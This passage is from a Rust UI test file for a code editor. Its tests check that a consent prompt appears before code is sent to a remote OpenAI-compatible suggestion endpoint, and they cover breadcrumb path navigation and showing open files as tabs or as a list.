    assert_eq!(h.app.settings.suggestions.sends_to(), None);
}

#[test]
fn a_remote_openai_compatible_endpoint_asks_before_sending() {
    use crate::settings::ProviderKind;
    let mut h = Harness::new("provider-allow");
    let s = &mut h.app.settings.suggestions;
    s.enabled = true;
    s.choose(ProviderKind::Chat);
    s.endpoint = "http://192.168.1.5:11434/v1".into();
    s.model = "qwen".into();
    suggestions_page(&mut h);
    assert!(h.has_text(
        "Code you edit would go to 192.168.1.5:11434. Nothing is sent until you allow it"
    ));
    assert!(
        h.app.settings.suggestions.missing().is_some(),
        "nothing sent yet"
    );
    h.click("Allow");
    assert!(h.has_text("Send your code to OpenAI-compatible?"));
    h.click("Use OpenAI-compatible");
    let s = &h.app.settings.suggestions;
    assert!(s.cloud_ok);
    assert_eq!(s.missing(), None);
    h.frame(vec![]);
    assert!(h.has_text("Code you edit is sent to 192.168.1.5:11434"));
}

mod breadcrumbs {
    use super::*;

    /// A project with folders, `src/panels/editor.rs` open and the Project
    /// panel hidden, so the only `src` or `panels` on screen is a crumb.
    fn project(name: &str) -> Harness {
        let mut h = Harness::with_files(
            name,
            &[
                ("src/app.rs", "fn main() {}\n"),
                ("src/panels/editor.rs", "// editor\n"),
                ("src/panels/menu.rs", "// menu\n"),
                ("src/panels/sub/deep.rs", "// deep\n"),
            ],
        );
        let file = h.dir.join("src/panels/editor.rs");
        h.ws().editor.open(&file);
        h.menu(Cmd::ToggleProject);
        h.frame(vec![]);
        h
    }

    fn active(h: &mut Harness) -> PathBuf {
        h.ws().editor.active_path().unwrap().to_path_buf()
    }

    impl Harness {
        fn right_click_button(&mut self, label: &str) {
            let id = self.button(label).unwrap_or_else(|| panic!("no {label}"));
            let b = self
                .nodes
                .iter()
                .find(|(n, _)| *n == id)
                .unwrap()
                .1
                .bounds()
                .unwrap();
            let pos = pos2(((b.x0 + b.x1) / 2.) as f32, ((b.y0 + b.y1) / 2.) as f32);
            for pressed in [true, false] {
                self.frame(vec![
                    Event::PointerMoved(pos),
                    Event::PointerButton {
                        pos,
                        button: egui::PointerButton::Secondary,
                        pressed,
                        modifiers: Modifiers::NONE,
                    },
                ]);
            }
            self.frame(vec![]);
        }
    }

    #[test]
    fn the_strip_shows_the_path_and_a_part_lists_its_folder() {
        let mut h = project("crumbs-list");
        for part in ["src", "panels", "editor.rs"] {
            assert!(h.has_button(&format!("Path › {part}")), "{part}");
        }
        assert!(!h.has_button("menu.rs"), "no list until a click");
        h.click("Path › panels");
        assert_eq!(h.ws().breadcrumbs.open_lists(), 1);
        assert!(h.has_button("menu.rs") && h.has_button("sub"));
        h.click("menu.rs");
        assert_eq!(active(&mut h), h.dir.join("src/panels/menu.rs"));
        assert_eq!(
            h.ws().breadcrumbs.open_lists(),
            0,
            "a file closes the lists"
        );
        assert!(h.has_button("Path › menu.rs"), "now the last crumb");
    }

    #[test]
    fn keys_open_a_folder_beside_and_esc_closes() {
        let mut h = project("crumbs-keys");
        h.click("Path › src");
        assert!(h.has_button("app.rs"));
        // The list starts on the path's next part, panels: → opens it.
        h.key(Key::ArrowRight);
        h.frame(vec![]);
        assert_eq!(h.ws().breadcrumbs.open_lists(), 2);
        assert!(h.has_button("sub"));
        // Its first row is sub; ↓ ↓ is menu.rs (after editor.rs), Enter opens it.
        h.key(Key::ArrowDown);
        h.key(Key::ArrowDown);
        h.key(Key::Enter);
        h.frame(vec![]);
        assert_eq!(active(&mut h), h.dir.join("src/panels/menu.rs"));
        h.click("Path › src");
        h.key(Key::Escape);
        h.frame(vec![]);
        assert_eq!(h.ws().breadcrumbs.open_lists(), 0);
        assert_eq!(h.doc_text(), "// menu\n", "the editor didn't see the keys");
    }

    #[test]
    fn reveal_in_project_opens_the_folders_down_to_it() {
        let mut h = project("crumbs-reveal");
        h.right_click_button("Path › panels");
        h.click("Reveal in Project");
        assert_eq!(h.ws().layout.side, Some(SideTool::Project));
        let dir = h.dir.clone();
        assert!(h.ws().file_tree.is_expanded(&dir.join("src")));
        assert!(h.ws().file_tree.is_expanded(&dir.join("src/panels")));
        assert!(!h.ws().file_tree.is_expanded(&dir.join("src/panels/sub")));
    }

    #[test]
    fn the_setting_and_the_view_menu_switch_it_off() {
        let mut h = project("crumbs-off");
        assert!(h.app.settings.editor.breadcrumbs, "on by default");
        assert!(h.app.menu_checks().breadcrumbs);
        h.menu(Cmd::Breadcrumbs);
        h.frame(vec![]);
        assert!(!h.app.settings.editor.breadcrumbs);
        assert!(!h.app.menu_checks().breadcrumbs);
        assert!(!h.has_button("Path › panels"), "no strip");
        h.menu(Cmd::Breadcrumbs);
        h.frame(vec![]);
        assert!(h.has_button("Path › panels"));
    }
}

// ---- Open files as tabs or a list ------------------------------------------

#[test]
fn open_files_show_as_tabs_or_as_a_list_in_the_project_panel() {
    use crate::settings::OpenFiles;
    let mut h = Harness::with_files("open-files-list", &[("cmd/a.go", "package a\n")]);
    let a = h.dir.join("cmd/a.go");
    h.ws().editor.open(&a);
    h.settle();
    let tabs = |h: &Harness| {
        h.nodes
            .iter()
            .filter(|(_, n)| n.role() == accesskit::Role::Tab)
            .count()
    };
    // Tabs, as ever: no list.
    assert_eq!(tabs(&h), 2);
    assert!(!h.has_text("Open Files"));

    // List: no tabs, and the files at the top of the Project panel. (cmd
    // is closed in the tree, so the only a.go is the list's.)
    h.app.settings.editor.open_files = OpenFiles::List;
    h.settle();
    assert_eq!(tabs(&h), 0);
    assert!(h.has_text("Open Files"));
    let y = |h: &Harness, text: &str| {
        h.nodes
            .iter()
            .find(|(_, n)| n.label() == Some(text) || n.value() == Some(text))
            .and_then(|(_, n)| n.bounds())
            .unwrap_or_else(|| panic!("no {text}"))
            .y0
    };
    assert!(y(&h, "Open Files") < y(&h, "Project"), "above the tree");
    h.ws().editor.active = 0;
    h.click("a.go");
    assert_eq!(h.ws().editor.active_path(), Some(a.as_path()));

    // The list switched off too: neither.
    h.app.settings.editor.open_files_list = false;
    h.settle();
    assert_eq!(tabs(&h), 0);
    assert!(!h.has_text("Open Files") && !h.has_button("a.go"));
}
